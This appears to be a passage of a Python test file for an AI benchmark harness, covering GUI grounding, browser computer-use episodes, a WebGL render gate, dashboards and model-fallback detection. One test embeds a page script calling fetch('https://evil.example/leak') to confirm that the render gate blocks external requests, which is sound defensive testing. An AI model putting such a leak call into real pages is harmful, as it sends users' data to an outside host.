"""Tests for ScreenSpot-Pro, Browser CUA Gym, 3D WebGL render gate, AA-3D, and SWE-bench Verified."""
from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

import httpx

from benchmarks.suites import GAMBIT_CATALOG, computer_use, docker_sandbox, visual_coding
from dashboard.orchestrator import PRESETS, STAGES, build_stage_command
from dashboard.server import DashboardServerHandle


class TestComputerUseAnd3D(unittest.TestCase):
    def test_screenspot_parser_grader_and_stratification(self) -> None:
        pos, neg = computer_use.self_check_screenspot_pro()
        self.assertTrue(pos)
        self.assertTrue(neg)
        pool = []
        for grp in computer_use._SCREENSPOT_GROUPS:
            for i in range(12):
                pool.append({
                    "id": f"{grp}_{i}",
                    "img_filename": f"{grp}/img_{i}.png",
                    "instruction": "click ok",
                    "img_size": [3840, 2160],
                    "bbox": [100, 100, 200, 200],
                    "group": grp,
                    "application": f"app_{i % 3}",
                    "ui_type": "icon" if i % 2 == 0 else "text",
                })
        picked = computer_use._stratify_screenspot(pool, 60)
        self.assertEqual(len(picked), 60)
        groups_cnt: dict[str, int] = {}
        for r in picked:
            groups_cnt[r["group"]] = groups_cnt.get(r["group"], 0) + 1
        self.assertEqual(set(groups_cnt.values()), {10})

    def test_browser_cua_screenshot_pruning_and_all_6_families_real_playwright(self) -> None:
        msgs = [
            {"role": "system", "content": "sys"},
            {"role": "user", "content": [{"type": "text", "text": "t1"}, {"type": "image_url", "image_url": {"url": "data:image/png;base64,A"}}]},
            {"role": "user", "content": [{"type": "text", "text": "t2"}, {"type": "image_url", "image_url": {"url": "data:image/png;base64,B"}}]},
            {"role": "user", "content": [{"type": "text", "text": "t3"}, {"type": "image_url", "image_url": {"url": "data:image/png;base64,C"}}]},
        ]
        pruned = computer_use._prune_old_screenshots(msgs, keep_last=2)
        self.assertIsInstance(pruned[1]["content"], str)
        self.assertIn("[earlier screenshot omitted]", pruned[1]["content"])
        self.assertIsInstance(pruned[2]["content"], list)
        self.assertIsInstance(pruned[3]["content"], list)

        pos, neg = computer_use.self_check_browser_cua_re()
        self.assertTrue(pos)
        self.assertTrue(neg)

    def test_aa_3d_real_webgl_render_gate_and_negative_controls(self) -> None:
        pos, neg = visual_coding.self_check_aa_3d_re()
        self.assertTrue(pos)
        self.assertTrue(neg)

        # Blocked non-whitelisted external request fails verification
        ext_html = (
            "<!DOCTYPE html><html><body style='margin:0'><canvas width='1280' height='720'></canvas>"
            "<script>fetch('https://evil.example/leak').catch(()=>{});"
            "function a(){requestAnimationFrame(a);}a();</script></body></html>"
        )
        ok_ext, reason_ext, _, m_ext = visual_coding._render_verify_3d_html(ext_html)
        self.assertFalse(ok_ext)
        self.assertTrue(reason_ext.startswith("blocked_external_requests"))
        self.assertGreater(m_ext.get("blocked_external_requests", 0), 0)

        # Optional VLM judge rubric integration on saved PNGs
        with tempfile.TemporaryDirectory() as td:
            vis = Path(td) / "visuals"
            out_dir = vis / "aa_3d_re"
            out_dir.mkdir(parents=True)
            fake_cand = mock.MagicMock()
            fake_cand.effective_max_tokens.return_value = 4096
            fake_cand.chat.return_value = {"content": visual_coding._OFFLINE_WEBGL_CUBE_HTML, "finish_reason": "stop", "completion_tokens": 200, "leaks": 0}
            fake_judge = mock.MagicMock()
            fake_judge.model = "vision-judge"
            fake_judge.effective_max_tokens.return_value = 512
            fake_judge.chat.return_value = {"content": '{"criteria":[true,true,true,false],"notes":"clean"}'}
            with (
                mock.patch.object(visual_coding, "AA_3D_TASKS", visual_coding.AA_3D_TASKS[:1]),
                mock.patch.dict(GAMBIT_CATALOG["aa_3d_re"], {"fast_n": 1}),
                mock.patch.object(visual_coding, "_check_aa3d_world_detailed", return_value=(True, "", False)),
            ):
                res = visual_coding.run_aa_3d_re(fake_cand, fast=True, visuals_dir=vis, judge_client=fake_judge, render_verify=True)
            self.assertEqual(res["summary"]["state"], "scored")
            row = res["rows"][0]
            self.assertEqual(row["visual_quality_pct"], 75.0)
            self.assertEqual(row["status"], "pass")
            self.assertTrue((vis / row["preview_artifact"]).is_file())
            self.assertTrue((vis / row["orbit_artifact"]).is_file())
            self.assertTrue((vis / row["zoom_artifact"]).is_file())

    def test_swebench_verified_docker_helpers_and_verdicts(self) -> None:
        pos, neg = docker_sandbox.self_check_swebench_verified_docker()
        self.assertTrue(pos)
        self.assertTrue(neg)

    def test_dashboard_serves_png_visuals_and_new_preset(self) -> None:
        self.assertIn("computer_use_and_3d", PRESETS)
        self.assertEqual(len(STAGES), 47)
        with tempfile.TemporaryDirectory() as td:
            rd = Path(td)
            cmd, _ = build_stage_command(
                "browser_cua_re",
                {"model": "m", "pack": "p", "wave": "w1", "provider": "openai", "auth_mode": "api_key", "options": {"effort": "low", "concurrency": 8}},
                {"id": "openai"},
                rd,
                rd / "p.jsonl",
            )
            self.assertEqual(cmd[cmd.index("--concurrency") + 1], "2")

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            with DashboardServerHandle(
                rigs_path=tmp / "rigs.json",
                dotenv_path=tmp / ".env",
                db_path=tmp / "state.db",
                runs_root=tmp / "runs",
            ) as base_url, httpx.Client(base_url=base_url, trust_env=False, timeout=10.0) as client:
                # Seed a run with HTML + hero/orbit/zoom PNGs and a browser_cua_re final PNG
                from dashboard import state as dash_state

                rdir = tmp / "runs" / "rvis"
                d3 = rdir / "visuals" / "aa_3d_re"
                d3.mkdir(parents=True)
                (d3 / "scene1.html").write_text("<html></html>", encoding="utf-8")
                png_sig = b"\x89PNG\r\n\x1a\n" + b"\x00" * 16
                (d3 / "scene1_hero.png").write_bytes(png_sig)
                (d3 / "scene1_orbit.png").write_bytes(png_sig)
                (d3 / "scene1_zoom.png").write_bytes(png_sig)
                (rdir / "aa_3d_re.json").write_text(json.dumps({
                    "rows": [{"id": "scene1", "title": "Scene One", "status": "pass", "render_fps": 60.0, "orbit_diff": 12.5, "visual_quality_pct": 75.0}]
                }), encoding="utf-8")
                dcua = rdir / "visuals" / "browser_cua_re"
                dcua.mkdir(parents=True)
                (dcua / "cua_admin_01_final.png").write_bytes(png_sig)

                st = dash_state.DashboardStore(tmp / "state.db")
                try:
                    st.create_run({
                        "id": "rvis", "rig_id": "n1", "model": "m", "pack": "p", "wave": "w1",
                        "preset": "computer_use_and_3d", "stages": ["aa_3d_re"], "provider": "local",
                        "auth_mode": "none", "transport": "http-v1", "status": "done", "run_dir": str(rdir),
                    })
                finally:
                    st.close()

                vis_res = client.get("/api/runs/rvis/visuals").json()["items"]
                d3_item = next(x for x in vis_res if x["id"] == "scene1")
                self.assertEqual(d3_item["render_fps"], 60.0)
                self.assertIn("preview_url", d3_item)
                self.assertIn("orbit_url", d3_item)
                self.assertIn("zoom_url", d3_item)
                png_r = client.get(d3_item["preview_url"])
                self.assertEqual(png_r.status_code, 200)
                self.assertEqual(png_r.headers["content-type"], "image/png")
                cua_item = next(x for x in vis_res if x["stage"] == "browser_cua_re")
                self.assertEqual(cua_item["kind"], "screenshot")

    def test_browser_cua_forwards_reasoning_details_and_normalizes_tool_calls(self) -> None:
        import copy

        seen_calls: list[list[dict]] = []
        rd = [{"type": "thinking", "thinking": "check button position", "signature": "sig-123"}]
        replies = [
            {
                "content": "",
                "finish_reason": "tool_calls",
                "reasoning_details": rd,
                "tool_calls": [
                    {"id": "", "type": "function", "function": {"name": "click", "arguments": {"x": 500, "y": 500}}},
                    {"id": "call_1", "type": "function", "function": {"name": "press_key", "arguments": {"key": "Tab"}}},
                ],
                "prompt_tokens": 100,
                "completion_tokens": 20,
                "leaks": 0,
            },
            {
                "content": "done",
                "finish_reason": "tool_calls",
                "tool_calls": [
                    {"id": "fin_1", "type": "function", "function": {"name": "finish", "arguments": "{}"}},
                ],
                "prompt_tokens": 110,
                "completion_tokens": 10,
                "leaks": 0,
            },
        ]

        fake_client = mock.MagicMock()
        fake_client.send_template_kwargs = False
        fake_client.provider = "anthropic"
        fake_client.effective_max_tokens.return_value = 16384

        def _fake_chat(msgs, **_kwargs):
            seen_calls.append(copy.deepcopy(msgs))
            return replies[len(seen_calls) - 1]

        fake_client.chat.side_effect = _fake_chat
        task = computer_use.BROWSER_CUA_TASKS[0]
        row = computer_use._run_cua_episode(fake_client, task)
        self.assertEqual(row["turns"], 2)
        self.assertEqual(len(seen_calls), 2)
        asst_turn1 = seen_calls[1][2]
        self.assertEqual(asst_turn1["role"], "assistant")
        self.assertIsNone(asst_turn1["content"])
        self.assertEqual(asst_turn1["reasoning_details"], rd)
        tc_ids = [tc["id"] for tc in asst_turn1["tool_calls"]]
        self.assertEqual(len(set(tc_ids)), 2)
        self.assertTrue(all(tc_ids))
        for tc in asst_turn1["tool_calls"]:
            self.assertIsInstance(tc["function"]["arguments"], str)
            self.assertIsInstance(json.loads(tc["function"]["arguments"]), dict)
        tool_msg_ids = [m["tool_call_id"] for m in seen_calls[1][3:5]]
        self.assertEqual(tool_msg_ids, tc_ids)

    def test_repo_no_undefined_names_ast(self) -> None:
        import ast
        import builtins

        builtin_names = set(dir(builtins)) | {
            "__file__", "__name__", "__doc__", "__package__", "__spec__", "__annotations__",
        }

        def target_names(node: ast.AST) -> set[str]:
            return {
                n.id for n in ast.walk(node)
                if isinstance(n, ast.Name) and isinstance(n.ctx, (ast.Store, ast.Del))
            }

        def collect_walrus_targets(node: ast.AST) -> set[str]:
            out: set[str] = set()
            for child in ast.iter_child_nodes(node):
                if isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef, ast.Lambda)):
                    continue
                if isinstance(child, ast.NamedExpr) and isinstance(child.target, ast.Name):
                    out.add(child.target.id)
                out |= collect_walrus_targets(child)
            return out

        def collect_assigned(node: ast.AST) -> set[str]:
            names: set[str] = set()
            for child in ast.iter_child_nodes(node):
                if isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
                    names.add(child.name)
                    continue
                if isinstance(child, ast.Import):
                    for a in child.names:
                        names.add(a.asname or a.name.split(".")[0])
                    continue
                if isinstance(child, ast.ImportFrom):
                    for a in child.names:
                        if a.name != "*":
                            names.add(a.asname or a.name)
                    continue
                if isinstance(child, ast.Name) and isinstance(child.ctx, (ast.Store, ast.Del)):
                    names.add(child.id)
                elif isinstance(child, ast.ExceptHandler) and child.name:
                    names.add(child.name)
                elif isinstance(child, ast.arg):
                    names.add(child.arg)
                elif isinstance(child, (ast.Global, ast.Nonlocal)):
                    names.update(child.names)
                elif isinstance(child, (ast.ListComp, ast.SetComp, ast.DictComp, ast.GeneratorExp)):
                    names |= collect_walrus_targets(child)
                    continue
                elif isinstance(child, ast.Lambda):
                    continue
                names |= collect_assigned(child)
            return names

        def check_file(path: Path) -> list[tuple[int, str]]:
            tree = ast.parse(path.read_text(encoding="utf-8", errors="replace"), filename=str(path))
            issues: list[tuple[int, str]] = []

            def visit(node: ast.AST, scopes: list[set[str]]) -> None:
                if isinstance(node, ast.Module):
                    s = collect_assigned(node)
                    for c in ast.iter_child_nodes(node):
                        visit(c, scopes + [s])
                    return
                if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
                    for d in node.decorator_list:
                        visit(d, scopes)
                    for d in node.args.defaults + [x for x in node.args.kw_defaults if x is not None]:
                        visit(d, scopes)
                    local = collect_assigned(node)
                    for a in (node.args.posonlyargs + node.args.args + node.args.kwonlyargs):
                        local.add(a.arg)
                    if node.args.vararg:
                        local.add(node.args.vararg.arg)
                    if node.args.kwarg:
                        local.add(node.args.kwarg.arg)
                    for stmt in node.body:
                        visit(stmt, scopes + [local])
                    return
                if isinstance(node, ast.ClassDef):
                    for d in node.decorator_list:
                        visit(d, scopes)
                    for b in node.bases:
                        visit(b, scopes)
                    for kw in node.keywords:
                        visit(kw.value, scopes)
                    cls_s = collect_assigned(node)
                    for stmt in node.body:
                        visit(stmt, scopes + [cls_s])
                    return
                if isinstance(node, ast.Lambda):
                    for d in node.args.defaults + [x for x in node.args.kw_defaults if x is not None]:
                        visit(d, scopes)
                    local = {a.arg for a in (node.args.posonlyargs + node.args.args + node.args.kwonlyargs)}
                    if node.args.vararg:
                        local.add(node.args.vararg.arg)
                    if node.args.kwarg:
                        local.add(node.args.kwarg.arg)
                    visit(node.body, scopes + [local])
                    return
                if isinstance(node, (ast.ListComp, ast.SetComp, ast.DictComp, ast.GeneratorExp)):
                    comp_s: set[str] = set()
                    for gen in node.generators:
                        visit(gen.iter, scopes + [comp_s])
                        comp_s |= target_names(gen.target)
                        for cond in gen.ifs:
                            visit(cond, scopes + [comp_s])
                    if isinstance(node, ast.DictComp):
                        visit(node.key, scopes + [comp_s])
                        visit(node.value, scopes + [comp_s])
                    else:
                        visit(node.elt, scopes + [comp_s])
                    return
                if isinstance(node, ast.AnnAssign):
                    if node.value is not None:
                        visit(node.value, scopes)
                    return
                if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load):
                    if node.id not in builtin_names and not any(node.id in s for s in scopes):
                        issues.append((node.lineno, node.id))
                    return
                for c in ast.iter_child_nodes(node):
                    visit(c, scopes)

            visit(tree, [])
            return issues

        repo_root = Path(__file__).resolve().parent.parent
        all_issues: dict[str, list[tuple[int, str]]] = {}
        for folder in ("benchmarks", "dashboard"):
            for py_path in sorted((repo_root / folder).rglob("*.py")):
                iss = check_file(py_path)
                if iss:
                    all_issues[str(py_path.relative_to(repo_root))] = iss
        self.assertEqual(all_issues, {}, f"Undefined names detected: {all_issues}")

    def test_browser_cua_key_alias_normalization_and_error_return(self) -> None:
        self.assertEqual(computer_use._normalize_key_chord("Down"), "ArrowDown")
        self.assertEqual(computer_use._normalize_key_chord("Return"), "Enter")
        self.assertEqual(computer_use._normalize_key_chord("Ctrl+Return"), "Control+Enter")
        self.assertEqual(computer_use._normalize_key_chord("esc"), "Escape")

        fake_page = mock.MagicMock()
        res_s, fin = computer_use._exec_gui_action(fake_page, "press_key", {"key": "Down"})
        self.assertFalse(fin)
        self.assertEqual(json.loads(res_s), {"ok": True, "action": "press_key", "key": "ArrowDown"})
        fake_page.keyboard.press.assert_called_once_with("ArrowDown")

        fake_page.keyboard.press.side_effect = RuntimeError('Keyboard.press: Unknown key: "BogusKey"')
        err_s, fin2 = computer_use._exec_gui_action(fake_page, "press_key", {"key": "BogusKey"})
        self.assertFalse(fin2)
        err_obj = json.loads(err_s)
        self.assertIn("error", err_obj)
        self.assertIn("BogusKey", err_obj["error"])

    def test_cyan_spaceport_3d_ungraded_visual_showcase_and_scorecard_exclusion(self) -> None:
        from benchmarks.frontier_scorecard import aggregate_artifacts
        from benchmarks.suites import runtime as rt

        # Exact prompt verification
        for section in (
            'Build a highly detailed, interactive "Cyan Orbital Spaceport" in pure-code Three.js',
            "1. Art Direction & Color Palette",
            "2. Deep Space & Orbital Megastructures",
            "3. Ground Base & Outlying Platforms",
            "4. Procedural Modeling & Rendering Notes",
            "5. Living Motion & Atmosphere",
            "6. Progressive Reveal Opening & One-Shot Camera",
        ):
            self.assertIn(section, visual_coding.CYAN_SPACEPORT_PROMPT)

        # effective_max_tokens caps safely across local/cloud and thinking on/off
        with rt.OpenAICompatClient("http://127.0.0.1:8888/v1", "m", provider="anthropic", effort="medium") as c_cm:
            self.assertEqual(c_cm.effective_max_tokens(49152), 64000)
        with rt.OpenAICompatClient("http://127.0.0.1:8888/v1", "m", provider="anthropic", effort="off") as c_co:
            self.assertEqual(c_co.effective_max_tokens(49152), 49152)
        with rt.OpenAICompatClient("http://127.0.0.1:8888/v1", "m", provider="local", effort="low") as c_lm:
            self.assertEqual(c_lm.effective_max_tokens(49152), 24576)
        with rt.OpenAICompatClient("http://127.0.0.1:8888/v1", "m", provider="local", effort="off") as c_lo:
            self.assertEqual(c_lo.effective_max_tokens(49152), 32768)

        # Ungraded showcase ALWAYS saves HTML & 3 PNGs even if truncated/length and stays excluded from composites
        with tempfile.TemporaryDirectory() as td:
            vis = Path(td) / "visuals"
            fake_cand = mock.MagicMock()
            fake_cand.effective_max_tokens.return_value = 64000
            fake_cand.chat.return_value = {
                "content": visual_coding._OFFLINE_WEBGL_CUBE_HTML,
                "finish_reason": "length",
                "prompt_tokens": 900,
                "completion_tokens": 64000,
                "leaks": 0,
            }
            res = visual_coding.run_cyan_spaceport_3d(fake_cand, visuals_dir=vis, render_verify=True)
            self.assertEqual(res["summary"]["state"], "review")
            self.assertIsNone(res["summary"]["score_pct"])
            self.assertEqual(res["summary"]["errors"], 0)
            row = res["rows"][0]
            self.assertTrue(row["truncated"])
            self.assertTrue(row["render_ok"])
            self.assertTrue((vis / row["artifact"]).is_file())
            self.assertTrue((vis / row["preview_artifact"]).is_file())
            self.assertTrue((vis / row["orbit_artifact"]).is_file())
            self.assertTrue((vis / row["zoom_artifact"]).is_file())

            # Excluded from IQ/Gambit composites in frontier_scorecard
            sc = aggregate_artifacts(
                model="m",
                pack="p",
                gambit_docs={
                    "cyan_spaceport_3d": res,
                    "voxel_worlds_re": {
                        "schema": "openllms-gambit/1.0",
                        "name": "Voxel Worlds",
                        "family": "Visual Coding & 3D",
                        "provenance": "open_reconstructed",
                        "diagnostic_trait": False,
                        "summary": {"state": "scored", "n": 8, "score_pct": 75.0, "errors": 0, "leaks": 0},
                    },
                },
            )
            self.assertEqual(sc["pillars"]["cyan_spaceport_3d"]["state"], "review")
            self.assertIsNone(sc["pillars"]["cyan_spaceport_3d"]["score_pct"])
            self.assertTrue(sc["pillars"]["cyan_spaceport_3d"]["diagnostic_trait"])
            self.assertEqual(sc["summary"]["gambit_reconstructed_composite"], 75.0)
            self.assertEqual(sc["summary"]["family_scores_reconstructed"]["Visual Coding & 3D"], 75.0)

    def test_browser_cua_preserves_screenshots_on_anthropic_signed_thinking(self) -> None:
        import copy

        def _run_4_turns(provider: str, with_rd: bool) -> list[list[dict]]:
            seen: list[list[dict]] = []
            rd = [{"type": "thinking", "thinking": "step", "signature": "sig-abc"}] if with_rd else None
            replies = [
                {"content": "", "finish_reason": "tool_calls", "reasoning_details": rd, "tool_calls": [{"id": f"c{i}", "type": "function", "function": {"name": "click", "arguments": {"x": 500, "y": 500}}}], "prompt_tokens": 50, "completion_tokens": 10, "leaks": 0}
                for i in range(1, 4)
            ] + [
                {"content": "done", "finish_reason": "tool_calls", "reasoning_details": rd, "tool_calls": [{"id": "c4", "type": "function", "function": {"name": "finish", "arguments": "{}"}}], "prompt_tokens": 50, "completion_tokens": 5, "leaks": 0}
            ]
            fake_client = mock.MagicMock()
            fake_client.send_template_kwargs = False
            fake_client.provider = provider
            fake_client.effective_max_tokens.return_value = 16384

            def _chat(msgs, **_kwargs):
                seen.append(copy.deepcopy(msgs))
                return replies[len(seen) - 1]

            fake_client.chat.side_effect = _chat
            row = computer_use._run_cua_episode(fake_client, computer_use.BROWSER_CUA_TASKS[0])
            self.assertEqual(row["turns"], 4)
            return seen

        def _count_images_and_omitted(msgs: list[dict]) -> tuple[int, int]:
            imgs = 0
            omitted = 0
            for m in msgs:
                c = m.get("content")
                if isinstance(c, list):
                    imgs += sum(1 for p in c if isinstance(p, dict) and p.get("type") == "image_url")
                elif isinstance(c, str) and "[earlier screenshot omitted]" in c:
                    omitted += 1
            return imgs, omitted

        seen_anth = _run_4_turns("anthropic", with_rd=True)
        anth_imgs, anth_omitted = _count_images_and_omitted(seen_anth[3])
        self.assertEqual(anth_imgs, 4)
        self.assertEqual(anth_omitted, 0)

        seen_loc = _run_4_turns("local", with_rd=False)
        loc_imgs, loc_omitted = _count_images_and_omitted(seen_loc[3])
        self.assertEqual(loc_imgs, 2)
        self.assertEqual(loc_omitted, 2)

    def test_is_local_endpoint_and_remote_compat_max_tokens(self) -> None:
        from benchmarks.provider_router import is_local_endpoint
        from benchmarks.suites.runtime import OpenAICompatClient

        self.assertTrue(is_local_endpoint("local", "https://example.com/v1"))
        self.assertTrue(is_local_endpoint("openai-compat", "http://127.0.0.1:8080/v1"))
        self.assertTrue(is_local_endpoint("openai-compat", "http://10.1.2.3:8080/v1"))
        self.assertTrue(is_local_endpoint("openai-compat", "http://studio.local:8080/v1"))
        self.assertFalse(is_local_endpoint("openai-compat", "https://api.subq.ai/v1"))
        self.assertFalse(is_local_endpoint("anthropic", ""))

        remote_cli = OpenAICompatClient(
            "https://api.subq.ai/v1",
            "subq-savant-latest",
            provider="openai-compat",
            effort="medium",
            max_tokens=2048,
        )
        local_cli = OpenAICompatClient(
            "http://127.0.0.1:8080/v1",
            "local-model",
            provider="openai-compat",
            effort="medium",
            max_tokens=2048,
        )
        try:
            self.assertEqual(remote_cli.effective_max_tokens(32768), 49152)
            self.assertEqual(local_cli.effective_max_tokens(32768), 24576)
        finally:
            remote_cli.close()
            local_cli.close()

    def test_high_context_local_max_tokens_and_thinking_temp(self) -> None:
        import http.server
        import sys
        import threading
        from benchmarks.provider_router import probe_model_max_len
        from benchmarks.suites.runtime import OpenAICompatClient

        bench_dir = str(Path(__file__).resolve().parent.parent / "benchmarks")
        added_path = False
        if bench_dir not in sys.path:
            sys.path.insert(0, bench_dir)
            added_path = True
        import mac_bench

        def _make_server(max_len: int):
            class _Handler(http.server.BaseHTTPRequestHandler):
                def do_GET(self):  # noqa: N802
                    body = json.dumps({"object": "list", "data": [{"id": "m-local", "max_model_len": max_len}]}).encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)

                def log_message(self, _fmt, *_args):
                    return

            srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
            th = threading.Thread(target=srv.serve_forever, daemon=True)
            th.start()
            return srv, th, f"http://127.0.0.1:{srv.server_address[1]}/v1"

        srv_big, th_big, url_big = _make_server(1048576)
        srv_small, th_small, url_small = _make_server(32768)
        big_cli = OpenAICompatClient(url_big, "m-local", provider="local", effort="max", max_tokens=2048)
        small_cli = OpenAICompatClient(url_small, "m-local", provider="local", effort="max", max_tokens=2048)
        try:
            self.assertEqual(probe_model_max_len(url_big, "m-local"), 1048576)
            self.assertEqual(probe_model_max_len(url_small, "m-local"), 32768)
            self.assertEqual(big_cli.effective_max_tokens(32768), 49152)
            self.assertEqual(small_cli.effective_max_tokens(32768), 24576)

            args_big = SimpleNamespace(
                provider="local", url=url_big, model="m-local", effort="max",
                max_tokens=None, timeout=None, concurrency=4, api_key_env="",
            )
            args_small = SimpleNamespace(
                provider="local", url=url_small, model="m-local", effort="max",
                max_tokens=None, timeout=None, concurrency=4, api_key_env="",
            )
            self.assertEqual(mac_bench.options(args_big, "svg").max_tokens, 32768)
            self.assertEqual(mac_bench.options(args_small, "svg").max_tokens, 16384)
        finally:
            big_cli.close()
            small_cli.close()
            srv_big.shutdown()
            srv_small.shutdown()
            srv_big.server_close()
            srv_small.server_close()
            th_big.join(timeout=2.0)
            th_small.join(timeout=2.0)
            if added_path and bench_dir in sys.path:
                sys.path.remove(bench_dir)

    def test_mlx_serve_reasoning_budget_and_taxonomy(self) -> None:
        import http.server
        import sys
        import threading
        from benchmarks.provider_router import mlx_reasoning_budget_for_effort, probe_server_owned_by
        from benchmarks.suites.runtime import OpenAICompatClient

        bench_dir = str(Path(__file__).resolve().parent.parent / "benchmarks")
        added_path = False
        if bench_dir not in sys.path:
            sys.path.insert(0, bench_dir)
            added_path = True
        import quant_compare

        self.assertIsNone(mlx_reasoning_budget_for_effort("off"))
        self.assertIsNone(mlx_reasoning_budget_for_effort("none"))
        self.assertEqual(mlx_reasoning_budget_for_effort("low"), -1)
        self.assertEqual(mlx_reasoning_budget_for_effort("medium"), -1)
        self.assertEqual(mlx_reasoning_budget_for_effort("high"), -1)
        self.assertEqual(mlx_reasoning_budget_for_effort("max"), -1)

        def _make_stub(owned_by: str):
            captured: list[dict] = []

            class _H(http.server.BaseHTTPRequestHandler):
                def do_GET(self):  # noqa: N802
                    body = json.dumps({
                        "object": "list",
                        "data": [{"id": "m-local", "owned_by": owned_by, "max_model_len": 1048576}],
                    }).encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)

                def do_POST(self):  # noqa: N802
                    ln = int(self.headers.get("Content-Length") or 0)
                    captured.append(json.loads(self.rfile.read(ln).decode("utf-8")))
                    body = json.dumps({
                        "id": "cmpl-1",
                        "object": "chat.completion",
                        "model": "m-local",
                        "choices": [{"index": 0, "message": {"role": "assistant", "content": "OK"}, "finish_reason": "stop"}],
                        "usage": {"prompt_tokens": 5, "completion_tokens": 1, "total_tokens": 6},
                    }).encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)

                def log_message(self, _fmt, *_args):
                    return

            srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _H)
            th = threading.Thread(target=srv.serve_forever, daemon=True)
            th.start()
            return srv, th, f"http://127.0.0.1:{srv.server_address[1]}/v1", captured

        s_mlx, t_mlx, u_mlx, cap_mlx = _make_stub("mlx-serve")
        s_ds, t_ds, u_ds, cap_ds = _make_stub("dsgb10")
        c_mlx_hi = OpenAICompatClient(u_mlx, "m-local", provider="local", effort="high", max_tokens=2048)
        c_mlx_max = OpenAICompatClient(u_mlx, "m-local", provider="local", effort="max", max_tokens=2048)
        c_ds_hi = OpenAICompatClient(u_ds, "m-local", provider="local", effort="high", max_tokens=2048)
        try:
            self.assertEqual(probe_server_owned_by(u_mlx, "m-local"), "mlx-serve")
            self.assertEqual(probe_server_owned_by(u_ds, "m-local"), "dsgb10")

            opts_hi = quant_compare.request_options(SimpleNamespace(
                provider="local", model="m-local", url=u_mlx, effort="high",
                max_tokens=2048, temperature=None, top_p=1.0, no_template_kwargs=False,
            ))
            opts_max = quant_compare.request_options(SimpleNamespace(
                provider="local", model="m-local", url=u_mlx, effort="max",
                max_tokens=2048, temperature=None, top_p=1.0, no_template_kwargs=False,
            ))
            opts_ds = quant_compare.request_options(SimpleNamespace(
                provider="local", model="m-local", url=u_ds, effort="high",
                max_tokens=2048, temperature=None, top_p=1.0, no_template_kwargs=False,
            ))
            self.assertEqual(opts_hi.get("reasoning_budget_tokens"), -1)
            self.assertEqual(opts_max.get("reasoning_budget_tokens"), -1)
            self.assertNotIn("reasoning_budget_tokens", opts_ds)

            c_mlx_hi.chat([{"role": "user", "content": "hi"}])
            c_mlx_max.chat([{"role": "user", "content": "hi"}])
            c_ds_hi.chat([{"role": "user", "content": "hi"}])
            self.assertEqual(cap_mlx[0].get("reasoning_budget_tokens"), -1)
            self.assertEqual(cap_mlx[1].get("reasoning_budget_tokens"), -1)
            self.assertNotIn("reasoning_budget_tokens", cap_ds[0])
        finally:
            c_mlx_hi.close()
            c_mlx_max.close()
            c_ds_hi.close()
            for srv, th in ((s_mlx, t_mlx), (s_ds, t_ds)):
                srv.shutdown()
                srv.server_close()
                th.join(timeout=2.0)
            if added_path and bench_dir in sys.path:
                sys.path.remove(bench_dir)

    def test_model_fallback_marked_fail_and_refusal_tracking(self) -> None:
        import sys
        from benchmarks.frontier_scorecard import aggregate_artifacts
        from benchmarks.provider_router import models_match_requested
        from benchmarks.suites.runtime import summarize_rows

        bench_dir = str(Path(__file__).resolve().parent.parent / "benchmarks")
        added_path = False
        if bench_dir not in sys.path:
            sys.path.insert(0, bench_dir)
            added_path = True
        try:
            import mac_bench

            # Model identity & silent fallback detection
            self.assertFalse(models_match_requested("claude-opus-5-6", "claude-opus-5-5"))
            self.assertFalse(models_match_requested("claude-sonnet-5-6", "claude-sonnet-5-5-20260301"))
            self.assertFalse(models_match_requested("DeepSeek-V4.1-Flash-1214", "DeepSeek-V4.1-Flash-1214-turbo"))
            self.assertTrue(models_match_requested("claude-opus-5-6", "claude-opus-5-6-20260501"))
            self.assertTrue(models_match_requested("subq-savant-latest", "subq-savant-1.5"))
            self.assertTrue(models_match_requested("grok-4.7", "grok-4.7-2026-11-15"))

            # High-concurrency off-thinking timeout floor bump (c=8 stays 120s, c>=16 bumps to 300s)
            self.assertEqual(
                mac_bench.options(SimpleNamespace(effort="off", max_tokens=None, timeout=None, concurrency=8), "holdout").timeout,
                120,
            )
            self.assertEqual(
                mac_bench.options(SimpleNamespace(effort="off", max_tokens=None, timeout=None, concurrency=32), "ifbench-all").timeout,
                300,
            )

            # summarize_rows grades fallback items 0 credit and fails the stage
            gambit_rows = [
                {"id": f"q{i}", "status": "pass", "served_model": "claude-opus-5-6", "seconds": 1.0, "leaks": 0}
                for i in range(99)
            ] + [
                {
                    "id": "q99",
                    "status": "pass",
                    "served_model": "claude-opus-5-5",
                    "model_fallback": True,
                    "seconds": 1.0,
                    "leaks": 0,
                }
            ]
            g_doc = summarize_rows(
                "math_500",
                gambit_rows,
                12.0,
                meta={"name": "MATH-500", "family": "Math & Science", "provenance": "upstream_public", "modality": "text"},
                expected_n=100,
            )
            self.assertEqual(g_doc["summary"]["state"], "fallback_failed")
            self.assertTrue(g_doc["summary"]["fallback_failed"])
            self.assertIsNone(g_doc["summary"]["score_pct"])
            self.assertEqual(g_doc["summary"]["fallbacks"], 1)
            self.assertEqual(g_doc["summary"]["fallback_models"], ["claude-opus-5-5"])
            self.assertEqual(g_doc["summary"]["passed"], 99)

            # mac_bench.overview marks mixed fallback responses as fallback_failed
            fb_mac = {
                "panel": "ifbench-all",
                "model": "claude-opus-5-6",
                "pack": "Claude-Opus-5.6",
                "wall_s": 10.0,
                "rows": [
                    {"id": "1", "status": "pass", "strict": True, "loose": True, "served_model": "claude-opus-5-6", "seconds": 1.0, "input": 10, "output": 5, "reasoning": 0},
                    {"id": "2", "status": "pass", "strict": True, "loose": True, "served_model": "claude-opus-5-5", "seconds": 1.0, "input": 10, "output": 5, "reasoning": 0},
                ],
            }
